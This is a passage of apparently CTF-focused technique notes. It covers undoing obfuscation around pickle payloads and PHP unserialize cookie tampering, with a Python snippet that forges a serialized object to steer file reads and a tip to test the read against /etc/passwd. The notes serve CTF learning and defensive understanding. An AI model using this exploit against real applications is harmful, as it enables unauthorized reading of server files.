**Key insight:** Obfuscation layers like ROT13, hex, zlib, or XOR do not change the pickle threat model — just compose the inverse transforms before sending. Identify the wrapper by round-tripping a known value (e.g. encode an empty list locally, compare against the server output); any 1:1 byte-for-byte mapping is a substitution cipher and trivially invertible.

**References:** TAMUctf 2019 — VeggieTales, writeup 13424

---

---

## PHP unserialize Property Tampering Without Magic Methods (distilled: dis MediaDrive, 2026-08-08)

**Pattern:** An unsigned client-side cookie is a raw PHP serialized object (URL-decoded value starts with `O:<len>:"Class":...`), and endpoints call `@unserialize()` on it, checking only the class name via `instanceof`. The class has public properties that drive downstream sinks — a charset for `iconv()`, a `basePath` prefix for file reads, a role/name — but no magic methods. There is no POP/gadget chain: the exploit is pure data tampering. Forge the object with hostile property values and let the application's own file/DB/command sinks consume them.

**Detection:**
- `Set-Cookie` whose URL-decoded value looks like `O:4:"User":3:{s:4:"name";s:5:"guest";...}` — PHP serialize format is unmistakable
- Source: `unserialize($_COOKIE[...])` with no HMAC/signature verification
- Trace what each public property feeds: `iconv($enc, "UTF-8//IGNORE", $path)`, `$basePath . $param`, permission checks on `$role`

**Exploit shape:**

```python
import requests, urllib.parse

# Mirror the class layout with hostile property values
cookie = 'O:4:"User":3:{s:4:"name";s:5:"guest";s:8:"encoding";s:8:"UTF-16LE";s:8:"basePath";s:0:"";}'
# PITFALL: the serialized string contains ';' — a raw Cookie header value
# gets split into multiple cookies. URL-encode the WHOLE value first.
r = requests.get(TARGET + "/read.php",
                 headers={"Cookie": "user=" + urllib.parse.quote(cookie, safe="")})
```

**Pitfalls:**
- UI forms offering a fixed whitelist of values (e.g. four encoding choices in a profile page) are a fake boundary — forge the cookie directly; the whitelist is usually not re-validated server-side.
- `s:<len>` prefixes must match each value's exact byte length or `unserialize` fails silently (the `@` suppresses the warning) — the endpoint then just behaves as if no cookie was sent, looking like "the exploit didn't work".
- Confirm the primitive against a known-stable file (`/etc/passwd`) before probing flag locations; HTTP 200 proves nothing on apps that render errors inline.

**Key insight:** When you spot PHP `unserialize`, don't only hunt POP chains and magic methods. If public properties feed a charset, path prefix, or config flag, tampering them alone may be the whole exploit. See server-side-advanced.md "Charset Conversion After Blacklist Check" for pairing this with a check-vs-conversion bypass.

**References:** MediaDrive (PHP source shipped as challenge attachment), solved 2026-08-08
